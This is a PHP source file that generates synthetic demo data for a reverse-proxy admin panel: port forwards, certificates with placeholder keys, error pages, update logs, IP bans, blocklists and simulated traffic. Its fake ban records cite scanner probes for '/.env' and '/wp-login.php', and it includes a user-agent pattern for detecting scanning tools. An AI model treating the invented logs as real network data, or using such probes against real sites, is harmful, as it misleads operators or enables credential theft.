            ['id' => 2, 'name' => 'Nextcloud Talk (TURN)', 'protocol' => 'both', 'listen_port' => 3478, 'target_host' => '192.168.10.51', 'target_port' => 3478,
                'access_mode' => 'public', 'ip_allow' => [], 'enabled' => true, 'notes' => 'Videokonferenzen mit Kunden',
                'status' => ['active' => 2, 'total' => 186, 'denied' => 0, 'bytes_in' => 2_810_000_000, 'bytes_out' => 3_040_000_000]],
            ['id' => 3, 'name' => 'Fernwartung Buchhaltung', 'protocol' => 'tcp', 'listen_port' => 3390, 'target_host' => '192.168.10.111', 'target_port' => 3389,
                'access_mode' => 'custom', 'ip_allow' => ['192.0.2.77'], 'enabled' => true, 'notes' => 'Nur die feste IP des Steuerbüros',
                'status' => ['active' => 0, 'total' => 9, 'denied' => 143, 'bytes_in' => 61_000_000, 'bytes_out' => 742_000_000]],
            ['id' => 4, 'name' => 'Syslog NAS', 'protocol' => 'udp', 'listen_port' => 5514, 'target_host' => '192.168.10.20', 'target_port' => 514,
                'access_mode' => 'internal', 'ip_allow' => [], 'enabled' => false, 'notes' => 'Nur bei der Fehlersuche einschalten'],
        ];
        $recent = [];
        $r = self::rng('proxy-streams-'.intdiv($now, 600_000));
        $ago = 40;
        for ($i = 0; $i < 22; $i++) {
            $pick = $r->getInt(1, 10);
            [$sid, $name, $proto] = match (true) {
                $pick <= 5 => [1, 'Gitea SSH', 'tcp'],
                $pick <= 7 => [2, 'Nextcloud Talk (TURN)', 'udp'],
                default => [3, 'Fernwartung Buchhaltung', 'tcp'],
            };
            $denied = $sid === 3 && $pick < 10;
            [$ip, $country] = match (true) {
                $denied => [array_keys(self::SCANNERS)[$r->getInt(0, count(self::SCANNERS) - 1)], ''],
                $sid === 3 => ['192.0.2.77', 'DE'],
                default => [array_keys(self::REMOTE)[$r->getInt(0, 7)], 'DE'],
            };
            $country = $country === '' ? self::SCANNERS[$ip][0] : $country;
            $seconds = $denied ? 0 : ($sid === 2 ? $r->getInt(600, 3900) : ($sid === 3 ? $r->getInt(900, 5400) : $r->getInt(2, 40)));
            $recent[] = ['ts' => $now - $ago * 1000, 'stream_id' => $sid, 'name' => $name, 'protocol' => $proto, 'ip' => $ip, 'country' => $country,
                'bytes_in' => $denied ? 0 : $r->getInt(4000, 900_000) * ($sid === 1 ? 1 : 40), 'bytes_out' => $denied ? 0 : $r->getInt(9000, 4_000_000) * ($sid === 1 ? 1 : 30),
                'seconds' => $seconds, 'denied' => $denied];
            $ago += $r->getInt(240, 2600);
        }

        return ['service_ok' => true, 'streams' => $streams, 'recent' => $recent];
    }

    // ---- certificates -----------------------------------------------------------------------

    private function certificates(): array
    {
        $hosts = [];
        foreach (self::HOSTS as $id => $h) {
            foreach ($h[0] as $d) {
                $hosts[] = ['host_id' => $id, 'domain' => $d, 'kind' => $h[1], 'enabled' => $h[7]['enabled'] ?? true, 'status' => 'ok',
                    'source' => 'auto', 'issuer' => "Let's Encrypt", 'not_after' => $this->certExpiry($id)];
            }
        }

        return ['hosts' => $hosts, 'custom' => [
            ['id' => 'c1', 'name' => 'Firmen-CA intern', 'domains' => ['*.intern.muster.example'], 'issuer' => 'Muster GmbH Root CA',
                'not_before' => self::agoTs(125 * 86400), 'not_after' => self::agoTs(-240 * 86400), 'fingerprint' => '4F:1A:9C:2E:77:B0:5D:13',
                'trusted' => false, 'created_at' => self::nowMs() - 125 * 86_400_000],
        ]];
    }

    private function acmeCerts(): array
    {
        $now = self::nowMs();
        $cert = fn (int $id, string $domain, string $note, int $age, int $left) => ['id' => $id, 'domain' => $domain, 'note' => $note,
            'created_at' => $now - $age * 86_400_000, 'path' => '/var/lib/pk95proxy/acme-export/'.$domain,
            'status' => ['not_before' => self::agoTs((90 - $left) * 86400), 'not_after' => self::agoTs(-$left * 86400), 'issuer' => "Let's Encrypt",
                'fingerprint' => strtoupper(substr(hash('sha256', $domain), 0, 40)), 'updated_at' => $now - (90 - $left) * 86_400_000]];

        return [
            $cert(1, 'pve1.muster.example', 'Proxmox-Knoten pve1 (Weboberfläche)', 52, 74),
            $cert(2, 'pve2.muster.example', 'Proxmox-Knoten pve2 (Weboberfläche)', 52, 74),
        ];
    }

    private function pem(int $id, string $file): mixed
    {
        $domain = [1 => 'pve1.muster.example', 2 => 'pve2.muster.example'][$id] ?? null;
        if ($domain === null) {
            return null;
        }
        $kind = $file === 'privkey' ? 'PRIVATE KEY' : 'CERTIFICATE';
        $body = "-----BEGIN {$kind}-----\nRGVtby1Nb2R1czoga2VpbiBlY2h0ZXMgWmVydGlmaWthdCwga2VpbiBlY2h0ZXIgU2NobMO8c3NlbC4=\n-----END {$kind}-----\n";

        return Http::response($body, 200, ['Content-Type' => 'application/x-pem-file',
            'Content-Disposition' => 'attachment; filename="'.$domain.'.'.$file.'.pem"']);
    }

    // ---- error pages, settings, maintenance ------------------------------------------------------

    private const ERROR_DEFAULTS = [
        'unavailable' => ['title' => 'Dienst gerade nicht verfügbar', 'text' => 'Dieser Dienst antwortet im Moment nicht. Die Seite versucht es automatisch weiter.'],
        'forbidden' => ['title' => 'Kein Zugriff', 'text' => 'Du hast von hier aus keinen Zugriff auf diesen Dienst.'],
        'not_found' => ['title' => 'Seite nicht gefunden', 'text' => 'Unter dieser Adresse gibt es nichts.'],
        'other' => ['title' => 'Etwas ist schiefgelaufen', 'text' => 'Die Anfrage konnte nicht bearbeitet werden.'],
        'maintenance' => ['title' => 'Wartungsarbeiten', 'text' => 'Dieser Dienst wird gerade gewartet und ist bald wieder da. Die Seite lädt sich automatisch neu.'],
    ];

    private function errorConfig(): array
    {
        $pages = array_map(fn ($p) => $p + ['html' => ''], self::ERROR_DEFAULTS);
        $pages['unavailable'] = ['title' => 'Dienst kurz nicht verfügbar',
            'text' => 'Dieser Dienst der Muster GmbH antwortet gerade nicht. Die IT ist informiert, die Seite versucht es automatisch weiter.', 'html' => ''];
        $pages['forbidden'] = ['title' => 'Nur im Firmennetz',
            'text' => 'Dieser Dienst ist nur im Büro oder über das VPN der Muster GmbH erreichbar. Fragen? it@muster.example', 'html' => ''];
        $pages['maintenance'] = ['title' => 'Wartungsarbeiten',
            'text' => 'Wir spielen gerade ein Update ein. In wenigen Minuten ist der Dienst wieder da.', 'html' => ''];

        return ['enabled' => true, 'pages' => $pages];
    }

    private function errorPages(): array
    {
        return ['defaults' => self::ERROR_DEFAULTS, 'config' => $this->errorConfig()];
    }

    private function errorPreview(string $key): mixed
    {
        $page = $this->errorConfig()['pages'][$key] ?? null;
        if ($page === null) {
            return null;
        }
        $code = ['unavailable' => '502', 'forbidden' => '403', 'not_found' => '404', 'other' => '500', 'maintenance' => '503'][$key];
        $label = $key === 'maintenance' ? 'Wartung' : 'Fehler '.$code;
        $html = '<!doctype html><html lang="de"><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>'.e($page['title']).'</title>'
            .'<style>body{margin:0;min-height:100vh;display:flex;align-items:center;justify-content:center;font-family:system-ui,sans-serif;background:#f3f4f6;color:#111827}'
            .'main{max-width:30rem;padding:2.5rem;background:#fff;border-radius:1rem;box-shadow:0 1px 3px rgba(0,0,0,.1);text-align:center}'
            .'small{color:#6b7280;text-transform:uppercase;letter-spacing:.08em}h1{font-size:1.5rem;margin:.5rem 0 1rem}p{color:#4b5563;line-height:1.5}</style></head>'
            .'<body><main><small>'.$label.'</small><h1>'.e($page['title']).'</h1><p>'.e($page['text']).'</p></main></body></html>';

        return Http::response($html, 200, ['Content-Type' => 'text/html; charset=utf-8']);
    }

    private function settings(): array
    {
        return ['acme_email' => 'it@muster.example', 'retention_days' => 30, 'trusted_proxies' => [],
            'default_action' => '404', 'default_html' => '', 'default_redirect' => ''];
    }

    private function status(): array
    {
        return ['caddy_ok' => true, 'geoip' => true, 'rows' => 1_684_213 + intdiv(self::agoTs(0), 60) % 997,
            'oldest_ts' => self::nowMs() - 30 * 86_400_000, 'db_bytes' => 412_336_128];
    }

    private function updates(): array
    {
        $now = self::nowMs();
        $tz = Format::timezone();
        $month = Carbon::now($tz)->startOfMonth()->setTime(4, 12)->getTimestampMs();
        $geoip = $month < $now ? $month : Carbon::now($tz)->subMonth()->startOfMonth()->setTime(4, 12)->getTimestampMs();
        $run = fn (int $id, int $ago, string $action, string $trigger, string $log) => ['id' => $now - $ago, 'started' => $now - $ago,
            'finished' => $now - $ago + 41_000, 'action' => $action, 'trigger' => $trigger, 'ok' => true, 'changes' => [], 'log' => $log];

        return [
            'agent' => [
                'checked_at' => $now - 3 * 3_600_000 - 720_000, 'debian' => '13.2', 'kernel' => '6.17.2-1-pve', 'running' => '',
                'components' => [
                    ['name' => 'Caddy', 'package' => 'caddy', 'installed' => 'v2.11.4'],
                    ['name' => 'PK95 Proxy', 'package' => 'pk95proxy', 'installed' => self::VERSION.' (go1.26.11)'],
                    ['name' => 'Coraza (WAF)', 'package' => 'coraza', 'installed' => 'v2.6.2'],
                    ['name' => 'OWASP CRS', 'package' => 'crs', 'installed' => '4.25.0'],
                ],
                'upgrades' => [],
                'runs' => [
                    $run(1, 3 * 3_600_000 + 720_000, 'check', 'automatisch', "Komponenten geprüft\nCaddy v2.11.4, Coraza v2.6.2, CRS 4.25.0"),
                    $run(2, 2 * 86_400_000 + 5_400_000, 'firewall', 'automatisch', 'Ländersperre neu geladen: 4 Länder, 9.843 Netzbereiche'),
                    $run(3, $now - $geoip, 'geoip', 'automatisch', 'Länder-Datenbank geladen (DB-IP Lite, '.Carbon::createFromTimestampMs($geoip, $tz)->format('m/Y').')'),
                    $run(4, 9 * 86_400_000 + 3_000_000, 'check', 'manuell', 'Komponenten geprüft'),
                ],
            ],
            'queued' => false,
            'policy' => ['os' => 'off', 'caddy' => false, 'panel' => false],
            'go_version' => 'go1.26.12',
            'modules' => [
                ['path' => 'github.com/caddyserver/caddy/v2', 'version' => 'v2.11.4'], ['path' => 'github.com/corazawaf/coraza/v3', 'version' => 'v3.8.1'],
                ['path' => 'github.com/oschwald/maxminddb-golang/v2', 'version' => 'v2.1.0'], ['path' => 'golang.org/x/crypto', 'version' => 'v0.59.0'],
                ['path' => 'golang.org/x/net', 'version' => 'v0.47.0'], ['path' => 'golang.org/x/sys', 'version' => 'v0.38.0'],
                ['path' => 'modernc.org/sqlite', 'version' => 'v1.40.1'], ['path' => 'github.com/google/nftables', 'version' => 'v0.3.0'],
            ],
            'caddy_go_version' => 'go1.26.12',
            'caddy_modules' => [
                ['path' => 'github.com/caddyserver/caddy/v2', 'version' => 'v2.11.9'], ['path' => 'github.com/klauspost/compress', 'version' => 'v1.20.5'],
                ['path' => 'go.opentelemetry.io/otel', 'version' => 'v1.48.0'],
            ],
            'vulns' => ['checked_at' => $now - 5 * 3_600_000 - 1_260_000, 'caddy_checked' => true, 'vulns' => []],
            'geoip_date' => $geoip,
            'core_mode' => true,
        ];
    }

    // ---- security -----------------------------------------------------------------------------

    private function security(): array
    {
        $now = self::nowMs();
        $ban = fn (string $ip, string $reason, int $strikes, string $detail, string $host, int $minutesAgo, ?int $hours = null) => [
            'ip' => $ip, 'country' => (self::SCANNERS[$ip] ?? ['DE'])[0], 'reason' => $reason, 'strikes' => $strikes, 'detail' => $detail, 'host' => $host,
            'created_at' => $now - $minutesAgo * 60_000,
            'expires_at' => $hours === 0 ? 0 : $now - $minutesAgo * 60_000 + ($hours ?? [1 => 1, 2 => 7, 3 => 30][$strikes]) * 3_600_000,
        ];
        $bans = [
            $ban('198.51.100.230', 'repeat', 1, '30× /api/token/ in 52 s', 'paperless.muster.example', 12),
            $ban('192.0.2.41', 'waf', 1, '12 Blocks der Web-Firewall', 'git.muster.example', 21),
            $ban('203.0.113.77', 'auth', 1, '24 fehlgeschlagene Anmeldungen', 'vault.muster.example', 38),
            $ban('192.0.2.188', 'scan', 2, '/.env', 'nextcloud.muster.example', 130),
            $ban('203.0.113.9', 'not_found', 2, '41 verschiedene Pfade mit 404', 'wiki.muster.example', 300),
            $ban('203.0.113.212', 'unknown_hosts', 3, 'dev.muster.example, staging.muster.example, mail.muster.example', '', 660),
            $ban('203.0.113.150', 'scan', 3, '/wp-login.php', 'status.muster.example', 1200),
            $ban('192.0.2.99', 'manual', 1, 'Von Hand gesperrt: wiederholte Spam-Anfragen', '', 12 * 1440, 0),
        ];
        $bans[1]['country'] = 'IN';
        $bans[0]['country'] = 'DE';
        $bans[7]['country'] = 'US';

        return [
            'mode' => 'block', 'blocked' => ['CN', 'KP', 'IR', 'RU'], 'allowed' => [], 'queued' => false, 'running' => '',
            'firewall' => ['mode' => 'block', 'countries' => ['CN', 'KP', 'IR', 'RU'], 'networks' => 9843, 'applied_at' => $now - 2 * 86_400_000 - 5_400_000,
                'dropped' => 184_233 + intdiv($now, 60_000) % 500],
            'guard' => ['enabled' => true, 'window_minutes' => 10, 'scan_hits' => 3, 'not_found' => 30, 'auth_fails' => 10, 'unknown_hosts' => 5,
                'repeat_hits' => 30, 'waf_blocks' => 10, 'ban_hours' => 1, 'exempt' => [self::PUBLIC_IP, '192.0.2.77'], 'notify' => true],
            'bans' => $bans,
            'bans_total' => count($bans),
            'ban_status' => ['applied_at' => $now - 12 * 60_000, 'dropped' => 4127],
            'hide_server' => true,
            'blocklist_networks' => 61_646,
        ];
    }

    private function blocklists(): array
    {
        $fetched = self::nowMs() - 17 * 60_000;
        $list = fn (string $id, string $name, string $description, int $count, array $extra = []) => $extra + ['id' => $id, 'name' => $name,
            'description' => $description, 'urls' => [], 'enabled' => false, 'count' => $count, 'fetched_at' => $count > 0 ? $fetched : 0];

        return [
            'lists' => [
                $list('all', 'Gesamtliste', 'Spamhaus DROP, FireHOL, blocklist.de, DShield und Botnetze zusammen. Ohne Tor, Cloud-Netze und KI-Bots.', 61_234,
                    ['recommended' => true, 'enabled' => true]),
                $list('spamhaus', 'Spamhaus DROP', 'Netze, die vollständig von Kriminellen kontrolliert werden.', 1_412, ['included_by' => 'Gesamtliste']),
                $list('firehol', 'FireHOL', 'FireHOL Level 1, eine Sammlung von Netzen mit sehr wenigen Fehlalarmen.', 4_486, ['included_by' => 'Gesamtliste']),
                $list('blocklistde', 'blocklist.de', 'Adressen, die andere Server in den letzten Tagen wegen Angriffen gemeldet haben. Trifft selten auch befallene Privatanschlüsse.', 54_917,
                    ['included_by' => 'Gesamtliste']),
                $list('dshield', 'DShield', 'Die Netze, aus denen gerade am meisten gescannt wird.', 20, ['included_by' => 'Gesamtliste']),
                $list('botnets', 'Botnetze', 'Steuerserver von Botnetzen, vom Feodo Tracker (abuse.ch).', 399, ['included_by' => 'Gesamtliste']),
                $list('tor', 'Tor', 'Alle Tor-Ausgangsknoten.', 0, ['warning' => 'Sperrt auch alle harmlosen Tor-Nutzer.']),
                $list('cloud', 'Cloud-Netze', 'AWS, Google Cloud, Oracle Cloud und DigitalOcean. Andere Anbieter, etwa Azure oder Hetzner, sind nicht dabei.', 0,
                    ['warning' => 'Sperrt auch nützliche Dienste aus diesen Netzen, etwa externes Monitoring, Webhooks und VPNs. Solche Adressen gehören unter „Nie sperren“.']),
                $list('aibots', 'KI-Bots', 'OpenAI und Perplexity. Anbieter, die keine Adressen veröffentlichen, erkennt diese Liste nicht.', 412, ['enabled' => true]),
            ],
            'status' => ['networks' => 61_646, 'dropped' => 23_871 + intdiv(self::nowMs(), 120_000) % 300, 'applied_at' => $fetched],
        ];
    }

    // ---- health --------------------------------------------------------------------------------

    private function health(): array
    {
        $now = self::nowMs();
        $bucket = 1_800_000;
        $to = (intdiv($now, $bucket) + 1) * $bucket;
        $outageFrom = $now - self::OUTAGE_START * 1000;
        $outageTo = $now - self::OUTAGE_END * 1000;
        $hosts = [];
        foreach (self::HOSTS as $id => $h) {
            if ($h[1] !== 'proxy') {
                continue;
            }
            $enabled = $h[7]['enabled'] ?? true;
            $timeline = [];
            for ($ts = $to - 86_400_000; $ts < $to; $ts += $bucket) {
                $total = $enabled ? (int) min(30, max(0, ($now - $ts) / 60_000)) : 0;
                $failed = $id === 5 && $ts < $outageTo && $ts + $bucket > $outageFrom ? 4 : 0;
                $timeline[] = ['ts' => $ts, 'ok' => max(0, $total - $failed), 'total' => $total];
            }
            $latency = [1 => 38, 2 => 6, 3 => 14, 4 => 22, 5 => 31, 6 => 4, 7 => 11, 9 => 19, 11 => 0][$id];
            $hosts[] = [
                'host_id' => $id, 'domains' => $h[0], 'target' => $h[2].'://'.$h[3].':'.$h[4], 'enabled' => $enabled, 'maintenance' => false,
                'known' => $enabled, 'up' => $enabled, 'since' => $id === 5 ? $outageTo : $now - (self::CREATED[$id] - 1) * 86_400_000,
                'fails' => 0, 'last_ts' => $now - 1000 * (7 + $id * 4), 'status' => $enabled ? 200 : 0,
                'latency_ms' => $enabled ? $latency + self::hash01('lat'.$id.intdiv($now, 60_000)) * $latency * 0.4 : 0,
                'error' => '',
                'uptime_24h' => $enabled ? ($id === 5 ? 99.72 : 100.0) : null,
                'uptime_7d' => $enabled ? [5 => 99.96, 3 => 99.88, 7 => 100.0][$id] ?? 100.0 : null,
                'uptime_30d' => $enabled ? [5 => 99.99, 3 => 99.97, 7 => 99.91, 1 => 99.98][$id] ?? 100.0 : null,
                'avg_ms' => $enabled ? $latency * 1.1 : null,
                'timeline' => $timeline,
            ];
        }
        $event = fn (int $eid, int $hostId, int $ago, bool $up, string $detail) => ['id' => $eid, 'host_id' => $hostId,
            'domain' => self::HOSTS[$hostId][0][0], 'ts' => $now - $ago, 'up' => $up, 'detail' => $detail];

        return ['now' => $now, 'hosts' => $hosts, 'events' => [
            $event(18, 5, self::OUTAGE_END * 1000, true, 'HTTP 200'),
            $event(17, 5, self::OUTAGE_START * 1000, false, 'Verbindung abgelehnt'),
            $event(16, 3, 4 * 86_400_000 + 7_200_000, true, 'HTTP 200'),
            $event(15, 3, 4 * 86_400_000 + 7_920_000, false, 'Zeitüberschreitung nach 5 s'),
            $event(14, 7, 9 * 86_400_000 + 3_600_000, true, 'HTTP 200'),
            $event(13, 7, 9 * 86_400_000 + 5_880_000, false, 'Verbindung abgelehnt'),
            $event(12, 1, 23 * 86_400_000 + 1_800_000, true, 'HTTP 200'),
            $event(11, 1, 23 * 86_400_000 + 2_520_000, false, 'HTTP 503'),
        ]];
    }

    // ---- request generator --------------------------------------------------------------------

    /**
     * One request (without id and ts). $ts (ms) places it in time: during the Paperless outage
     * its requests fail with 502.
     *
     * @return array<string, mixed>
     */
    private function request(Randomizer $r, ?int $ts): array
    {
        $profile = self::pickKey($r, ['lan' => 30, 'sync' => 14, 'remote' => 13, 'apps' => 5, 'uptime' => 16, 'bots' => 4, 'scan' => 9, 'redirect' => 3, 'external' => 6]);
        $user = '';
        $proto = 'HTTP/2.0';
        $referer = '';
        switch ($profile) {
            case 'lan':
                $ip = self::pickOne($r, array_keys(self::LAN_PCS));
                [$user, $ua] = self::LAN_PCS[$ip];
                $country = 'LAN';
                $domain = self::pickKey($r, ['nextcloud.muster.example' => 42, 'wiki.muster.example' => 18, 'paperless.muster.example' => 14,
                    'git.muster.example' => 10, 'vault.muster.example' => 8, 'home.muster.example' => 3, 'nas.muster.example' => 3, 'status.muster.example' => 2]);
                $route = self::pickRoute($r, self::ROUTES[$domain]);
                break;
            case 'sync':
                if ($r->getInt(0, 1) === 0) {
                    $ip = self::pickOne($r, array_slice(array_keys(self::LAN_PCS), 0, 10));
                    [$user] = self::LAN_PCS[$ip];
                    $country = 'LAN';
                } else {
                    $ip = self::pickOne($r, array_keys(self::REMOTE));
                    [$country, $user] = self::REMOTE[$ip];
                }
                $ua = self::pickOne($r, self::UA_SYNC);
                $domain = 'nextcloud.muster.example';
                $route = self::pickRoute($r, self::ROUTES['nextcloud-sync']);
                $proto = $r->getInt(0, 2) === 0 ? 'HTTP/1.1' : 'HTTP/2.0';
                break;
            case 'remote':
                $ip = self::pickOne($r, array_keys(self::REMOTE));
                [$country, $user, $ua] = self::REMOTE[$ip];
                $domain = self::pickKey($r, ['nextcloud.muster.example' => 38, 'vault.muster.example' => 18, 'git.muster.example' => 12,
                    'wiki.muster.example' => 14, 'paperless.muster.example' => 8, 'home.muster.example' => 10]);
                $route = self::pickRoute($r, self::ROUTES[$domain]);
                $proto = $r->getInt(0, 3) === 0 ? 'HTTP/3.0' : 'HTTP/2.0';
                break;
            case 'apps':
                $lan = $r->getInt(0, 2) === 0;
                $ip = $lan ? self::pickOne($r, array_keys(self::LAN_PCS)) : self::pickOne($r, array_keys(self::REMOTE));
                $country = $lan ? 'LAN' : self::REMOTE[$ip][0];
                if ($r->getInt(0, 2) === 0) {
                    $ua = 'git/2.52.0';
                    $domain = 'git.muster.example';
                    $route = self::pickRoute($r, self::ROUTES['git-client']);
                    $proto = 'HTTP/1.1';
                } else {
                    $ua = 'Bitwarden_Mobile/2026.11.0 (iOS 26.1; Model iPhone)';
                    $domain = 'vault.muster.example';
                    $route = self::pickRoute($r, self::ROUTES['vault-app']);
                }
                break;
            case 'uptime':
                $ip = '192.168.10.5';
                $country = 'LAN';
                $ua = 'Uptime-Monitor/1.0';
                $domain = self::pickOne($r, array_keys(self::ROUTES['uptime']));
                [$path, $bytes] = self::ROUTES['uptime'][$domain];
                $route = [1, 'GET', $path, 200, $bytes, false, 4];
                $proto = 'HTTP/1.1';
                break;
            case 'bots':
                $ip = self::pickOne($r, array_keys(self::BOTS));
                [$country, $ua] = self::BOTS[$ip];
                $domain = self::pickKey($r, ['status.muster.example' => 40, 'nextcloud.muster.example' => 22, 'vault.muster.example' => 10,
                    'git.muster.example' => 14, 'wiki.muster.example' => 8, 'shop.muster.example' => 6]);
                $route = self::pickRoute($r, self::ROUTES['bots']);
                if ($domain === 'shop.muster.example') {
                    $route[3] = 404;
                    $route[5] = false;
                }
                $proto = 'HTTP/1.1';
                break;
            case 'scan':
                $ip = self::pickOne($r, array_keys(self::SCANNERS));
                [$country, $ua] = self::SCANNERS[$ip];
                $domain = self::pickKey($r, ['nextcloud.muster.example' => 12, 'vault.muster.example' => 8, 'git.muster.example' => 6,
                    'wiki.muster.example' => 6, 'status.muster.example' => 6, 'home.muster.example' => 5, self::PUBLIC_IP => 22, '' => 14,
                    'shop.muster.example' => 8, 'autodiscover.muster.example' => 6, 'mail.muster.example' => 7]);
                if ($ip === '203.0.113.77') {
                    $domain = 'vault.muster.example';
                    $route = [1, 'POST', '/identity/connect/token', 400, 180, false, 290, 700];
                } else {
                    $route = self::pickRoute($r, self::ROUTES['scan']);
                    // a reverse proxy in block mode refuses the obvious attacks itself
                    if (in_array($domain, ['nextcloud.muster.example', 'vault.muster.example', 'wiki.muster.example'], true) && $r->getInt(0, 3) === 0) {
                        $route[3] = 403;
                    }
                }
                $proto = $r->getInt(0, 3) === 0 ? 'HTTP/2.0' : 'HTTP/1.1';
                break;
            case 'redirect':
                $ip = $r->getInt(0, 1) === 0 ? self::pickOne($r, array_keys(self::REMOTE)) : '192.0.2.'.(20 + $r->getInt(0, 24));
                $country = self::REMOTE[$ip][0] ?? self::EXTERNAL_COUNTRIES[(int) substr($ip, 8) - 20];
                $ua = self::pickOne($r, [self::UA_CHROME, self::UA_SAFARI, self::UA_IPHONE, self::UA_FIREFOX]);
                if ($r->getInt(0, 2) === 0) {
                    // http:// typed or linked: Caddy sends it to https
                    $domain = self::pickOne($r, ['nextcloud.muster.example', 'wiki.muster.example', 'status.muster.example', 'vault.muster.example']);
                    $route = [1, 'GET', '/', 308, 0, false, 0];
                    $proto = 'HTTP/1.1';
                } else {
                    $domain = 'cloud.muster.example';
                    $route = self::pickRoute($r, self::ROUTES['cloud.muster.example']);
                }
                break;
            default: // customers and partners: share links and the status page
                $k = $r->getInt(0, 24);
                $ip = '192.0.2.'.(20 + $k);
                $country = self::EXTERNAL_COUNTRIES[$k];
                $ua = self::pickOne($r, [self::UA_CHROME, self::UA_CHROME, self::UA_SAFARI, self::UA_IPHONE, self::UA_ANDROID, self::UA_EDGE, self::UA_FIREFOX]);
                if ($r->getInt(0, 2) === 0) {
                    $domain = 'status.muster.example';
                    $route = self::pickRoute($r, self::ROUTES['status.muster.example']);
                } else {
                    $domain = 'nextcloud.muster.example';
                    $route = self::pickRoute($r, self::ROUTES['nextcloud-share']);
                    $referer = $r->getInt(0, 3) === 0 ? 'https://outlook.office.com/' : '';
                }
                break;
        }

        [, $method, $path, $status, $bytes, $page, $ms] = $route;
        $in = $route[7] ?? 0;
        $path = strtr($path, [
            '{user}' => $user ?: 'a.schmidt', '{n}' => (string) $r->getInt(120, 4890), '{token}' => self::pickOne($r, self::SHARE_TOKENS),
            '{icon}' => self::pickOne($r, self::ICONS), '{hash}' => substr(md5((string) $r->getInt(1, 6)), 0, 10),
        ]);
        if ($status === 304 && $r->getInt(0, 3) === 0) {
            $status = 200;
            $bytes = $r->getInt(80_000, 640_000);
        }
        $bytes = $bytes > 0 ? (int) round($bytes * $r->getFloat(0.6, 1.4)) : 0;
        $duration = round($ms * $r->getFloat(0.5, 1.8) + $r->getFloat(0.2, 2.0), 1);
        if ($domain === 'paperless.muster.example' && $ts !== null && $ts >= self::nowMs() - self::OUTAGE_START * 1000 && $ts < self::nowMs() - self::OUTAGE_END * 1000) {
            [$status, $bytes, $duration, $page] = [502, 2140, round($r->getFloat(0.4, 2.5), 1), false];
        }
        if ($page && $referer === '' && $r->getInt(0, 2) === 0) {
            $referer = 'https://'.$domain.'/';
        }
        [$client, $bot] = self::classify($ua);

        return [
            'host' => $domain, 'method' => $method, 'path' => $path, 'proto' => $proto, 'status' => $status, 'bytes' => $bytes,
            'bytes_in' => $in > 0 ? (int) round($in * $r->getFloat(0.5, 1.6)) : $r->getInt(180, 900), 'duration_ms' => $duration,
            'ip' => $ip, 'country' => $country, 'client' => $client, 'is_bot' => $bot, 'ua' => $ua, 'referer' => $referer,
            'page' => $page && $method === 'GET' && $status >= 200 && $status < 300,
        ];
    }

    /**
     * Client name and bot flag as PK95 Proxy derives them from the user agent (ingest.go).
     *
     * @return array{0: string, 1: bool}
     */
    private static function classify(string $ua): array
    {
        $lower = strtolower($ua);
        $bot = (bool) preg_match('/bot\b|bot\/|crawl|spider|slurp|scan|probe|headless|fetch/', $lower);
        $known = [['googlebot', 'Googlebot', true], ['bingbot', 'Bingbot', true], ['applebot', 'Applebot', true], ['gptbot', 'GPTBot', true],
            ['ahrefsbot', 'AhrefsBot', true], ['censys', 'Censys', true], ['zgrab', 'zgrab', true], ['masscan', 'masscan', true], ['nuclei', 'Nuclei', true],
            ['curl/', 'curl', false], ['python', 'Python', true], ['go-http-client', 'Go-HTTP-Client', true], ['edg/', 'Edge', false],
            ['firefox/', 'Firefox', false], ['crios/', 'Chrome', false], ['chrome/', 'Chrome', false], ['safari/', 'Safari', false]];
        foreach ($known as [$needle, $name, $isBot]) {
            if (str_contains($lower, $needle)) {
                return [$name, $isBot || $bot];
            }
        }
        $cut = strcspn($ua, '/ (');

        return [$cut > 0 ? substr($ua, 0, $cut) : $ua, $bot];
    }

    /** @return list<array<string, mixed>> the requests of one minute, oldest first (also after now) */
    private function minuteRows(int $minute): array
    {
        $count = $this->minuteCount($minute);
        if ($count === 0) {
            return [];
        }
        $r = self::rng('proxy-minute-'.$minute);
        $offsets = [];
        for ($i = 0; $i < $count; $i++) {
            $offsets[] = $r->getInt(0, 59_999);
        }
        sort($offsets);
        $rows = [];
        foreach ($offsets as $i => $offset) {
            $ts = $minute * 60_000 + $offset;
            $rows[] = ['id' => ($minute - self::ID_BASE_MINUTE) * 256 + $i, 'ts' => $ts] + $this->request($r, $ts);
        }

        return $rows;
    }

    /** Requests in one minute (minutes since the epoch): working hours busy, nights and weekends quiet. */
    private function minuteCount(int $minute): int
    {
        $ts = $minute * 60 + 30;
        $local = $ts + $this->offset($ts);
        $day = intdiv($local, 86400);
        $hour = intdiv($local % 86400, 3600);
        $weekday = ($day + 4) % 7; // 0 = Sunday
        $rate = in_array($weekday, [0, 6], true) ? 0.12 + 0.4 * self::RATE[$hour] : self::RATE[$hour];

        return (int) round($rate * 60 * (0.9 + 0.2 * self::hash01('d'.$day)) * (0.85 + 0.3 * self::hash01('m'.$minute)));
    }

    /** Requests between two moments (ms), the current minute pro rata. */
    private function countBetween(int $fromMs, int $toMs): float
    {
        $toMs = min($toMs, self::nowMs());
        $sum = 0.0;
        for ($m = intdiv($fromMs, 60_000); $m * 60_000 < $toMs; $m++) {
            $start = max($fromMs, $m * 60_000);
            $end = min($toMs, ($m + 1) * 60_000);
            if ($end > $start) {
                $sum += $this->minuteCount($m) * ($end - $start) / 60_000;
            }
        }

        return $sum;
    }

    private function offset(int $ts): int
    {
        $hour = intdiv($ts, 3600);

        return $this->offsets[$hour] ??= (new DateTimeZone(Format::timezone()))->getOffset(new DateTimeImmutable('@'.($hour * 3600)));
    }

    /** @return list<array<string, mixed>> */
    private function sample(): array
    {
        if (self::$sample === null) {
            $r = self::rng('proxy-sample');
            self::$sample = [];
            for ($i = 0; $i < 8000; $i++) {
                self::$sample[] = $this->request($r, null);
            }
        }

        return self::$sample;
    }

    /**
     * The sample with the filters of the statistics.
     *
     * @param  list<string>  $exclude
     * @return list<array<string, mixed>>
     */
    private function filtered(string $host = '', bool $hideBots = false, array $exclude = [], string $client = ''): array
    {
        return array_values(array_filter($this->sample(), fn ($row) => ($host === '' || $row['host'] === $host)
            && (! $hideBots || ! $row['is_bot']) && ! in_array($row['client'], $exclude, true) && ($client === '' || $row['client'] === $client)));
    }

    /** @return list<string> exclude_client values (repeated key) */
    private static function excluded(array $query): array
    {
        return array_values(array_filter(array_map('strval', (array) ($query['exclude_client'] ?? [])), fn ($c) => $c !== ''));
    }

    // ---- statistics ---------------------------------------------------------------------------

    private function stats(array $query): array
    {
        $now = self::nowMs();
        $range = in_array($query['range'] ?? '', ['1h', '24h', '7d', '30d'], true) ? $query['range'] : '24h';
        $host = (string) ($query['host'] ?? '');
